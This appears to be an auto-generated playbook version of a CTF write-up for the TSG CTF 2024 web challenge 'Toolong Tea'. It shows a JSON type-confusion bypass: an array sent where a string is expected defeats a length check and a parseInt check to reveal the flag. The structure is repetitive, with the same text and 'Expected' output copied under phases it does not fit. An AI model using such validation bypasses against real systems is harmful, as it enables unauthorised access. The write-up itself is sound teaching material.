# Toolong Tea

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A7D0F74213676812`
> Repository: siunam321/CTF-Writeups
> Original path: TSG-CTF-2024/Web/Toolong-Tea/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TSG-CTF-2024/Web/Toolong-Tea/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TSG CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 143 solves / 100 points Author: @fabon Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 143 solves / 100 points Author: @fabon Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Toolong Tea and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, file

## Phases

### enumeration: Enumeration

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding

Documented artifact:
{
    "num":"123"
}

**Expected:** POST / HTTP/1.1
Host: {target_ip}:4932
Content-Type: application/json
Content-Length: 15

{"num":"65536"}
...
HTTP/1.1 200 OK
[...]

Too long!
...
import { Hono } from "hono";

const flag = process.env.FLAG ?? "<REDACTED_FLAG>";

const app = new Hono();
[...]
app.post("/", async (c) => {
    try {
        const { num } = await c.req.json();
        if (num.length === 3 && [...num].every((d) => /\d/.test(d))) {
            const i = parseInt(num, 10);
            if (i === 65536) {
                return c.text(`Congratulations! ${flag}`);
            }
            return c.text("Please send 65536");
        }
        if (num.length > 3) {
            return c.text("Too long!");
        }
        return c.text("Please send 3-digit integer");
    } catch {
        return c.text("Invalid JSON", 500);
    }
});
...
const { num } = await c.req.json();
if (num.length === 3 && [...]) {
    [...]
}
...
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:31:38(HKT)]
└> node                      
[...]
> parseInt(["123", "456", "789"], 10);
123

### enumeration: Enumeration (command 2)

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding

```bash
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:30:58(HKT)]
└> file toolong_tea.tar.gz
toolong_tea.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:30:59(HKT)]
└> tar xvzf toolong_tea.tar.gz
toolong_tea/
toolong_tea/Dockerfile
toolong_tea/compose.yaml
toolong_tea/package-lock.json
toolong_tea/package.json
toolong_tea/public/
toolong_tea/public/index.html
toolong_tea/public/main.js
toolong_tea/server.js
```

**Expected:** POST / HTTP/1.1
Host: {target_ip}:4932
Content-Type: application/json
Content-Length: 15

{"num":"65536"}
...
HTTP/1.1 200 OK
[...]

Too long!
...
import { Hono } from "hono";

const flag = process.env.FLAG ?? "<REDACTED_FLAG>";

const app = new Hono();
[...]
app.post("/", async (c) => {
    try {
        const { num } = await c.req.json();
        if (num.length === 3 && [...num].every((d) => /\d/.test(d))) {
            const i = parseInt(num, 10);
            if (i === 65536) {
                return c.text(`Congratulations! ${flag}`);
            }
            return c.text("Please send 65536");
        }
        if (num.length > 3) {
            return c.text("Too long!");
        }
        return c.text("Please send 3-digit integer");
    } catch {
        return c.text("Invalid JSON", 500);
    }
});
...
const { num } = await c.req.json();
if (num.length === 3 && [...]) {
    [...]
}
...
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:31:38(HKT)]
└> node                      
[...]
> parseInt(["123", "456", "789"], 10);
123

### enumeration: Enumeration (command 3)

Index page: In here, we can submit a number. Let's try it! Burp Suite HTTP history: When we clicked the "submit" button, it'll send a POST request to / with a JSON object: After that, the server respond "Please send 65536". Let's try to submit number 65536! Response: Hmm... "Too long!"? To have a better understanding in this web application, we'll need to read its source code. In this challenge, we can download a file: After reading the source code a little bit, we can have the following finding

Documented artifact:
{
    "num":[
        "123",
        "456",
        "789"
    ]
}

**Expected:** POST / HTTP/1.1
Host: {target_ip}:4932
Content-Type: application/json
Content-Length: 15

{"num":"65536"}
...
HTTP/1.1 200 OK
[...]

Too long!
...
import { Hono } from "hono";

const flag = process.env.FLAG ?? "<REDACTED_FLAG>";

const app = new Hono();
[...]
app.post("/", async (c) => {
    try {
        const { num } = await c.req.json();
        if (num.length === 3 && [...num].every((d) => /\d/.test(d))) {
            const i = parseInt(num, 10);
            if (i === 65536) {
                return c.text(`Congratulations! ${flag}`);
            }
            return c.text("Please send 65536");
        }
        if (num.length > 3) {
            return c.text("Too long!");
        }
        return c.text("Please send 3-digit integer");
    } catch {
        return c.text("Invalid JSON", 500);
    }
});
...
const { num } = await c.req.json();
if (num.length === 3 && [...]) {
    [...]
}
...
┌[siunam♥Mercury]-(~/ctf/TSG-CTF-2024/Web/Toolong-Tea)-[2024.12.14|15:31:38(HKT)]
└> node                      
[...]
> parseInt(["123", "456", "789"], 10);
123

### exploitation: Exploitation

Armed with the above information, we can send the following POST request to get the flag! Response: Flag: <REDACTED_FLAG>

Documented artifact:
POST / HTTP/1.1
Host: {target_ip}:4932
Content-Type: application/json
Content-Length: 73

{
    "num":[
        "65536",
        "456",
        "789"
    ]
}

**Expected:** HTTP/1.1 200 OK
[...]

Congratulations! <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TSG-CTF-2024/Web/Toolong-Tea/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TSG-CTF-2024/Web/Toolong-Tea/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
